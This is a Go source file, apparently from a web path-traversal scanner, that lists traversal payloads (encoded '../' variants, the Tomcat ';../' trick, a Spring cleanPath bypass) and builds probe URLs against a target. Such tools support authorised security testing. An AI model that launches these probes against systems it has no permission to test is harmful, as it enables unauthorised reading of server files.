package pathfinder

import (
	"fmt"
	"net/url"
	"strings"

	"github.com/dptsec/pathfinder/pkg/utils"
)

type Payload struct {
	Description string
	Path        string
	Padding     string
	MinLevel    int
}

type PayloadRequest struct {
	URL         string
	Description string
}

var Payloads = []Payload{
	{
		Description: "Generic path traversal",
		Path:        "/..",
		Padding:     "/..",
		MinLevel:    1,
	},
	{
		Description: "Generic path traversal (URL encoded)",
		Path:        "/%2e%2e%2f",
		Padding:     "%2e%2e%2f",
		MinLevel:    1,
	},
	{
		Description: "Generic path traversal 2 (URL encoded slashes)",
		Path:        "/..%2f",
		Padding:     "..%2f",
		MinLevel:    1,
	},
	{
		Description: "Java based path normalization (Tomcat, others)",
		Path:        "/;../",
		Padding:     "../",
		MinLevel:    1,
	},
	{
		Description: "Spring cleanPath() vulnerability",
		Path:        "////",
		Padding:     "/../",
		MinLevel:    1,
	},
	/*
		 * TODO: this will need additional capabilities i.e. wordlist for detection
		{
			Description: "nginx alias traversal",
			Path:        "../",
			Padding:     "../",
			MinLevel:    2,
		},
	*/
}

func CreatePayloads(URL string) []PayloadRequest {
	var payloads []PayloadRequest

	levels, _, err := utils.ParsePath(URL)
	if err != nil {
		fmt.Printf("[-] CreatePayloads: %v\n", err)
		return payloads
	}

	parsed, err := url.Parse(URL)
	if err != nil {
		fmt.Printf("[-] CreatePayloads url.Parse: %v\n", err)
		return payloads
	}

	base := fmt.Sprintf("%s://%s%s", parsed.Scheme, parsed.Host, parsed.Path)
	for _, payload := range Payloads {
		if levels < payload.MinLevel {
			continue
		}

		segments := 1
		if levels > 1 {
			segments = levels - 1
		}

		current := base
		if strings.HasPrefix(payload.Path, "/") {
			current = utils.Trim(base, "/")
		}

		current += payload.Path
		if segments > 1 {
			current += strings.Repeat(payload.Padding, segments-1)
		}

		current = utils.Add(current, "/")
		payloads = append(payloads, PayloadRequest{URL: current, Description: payload.Description})
	}

	return payloads
}
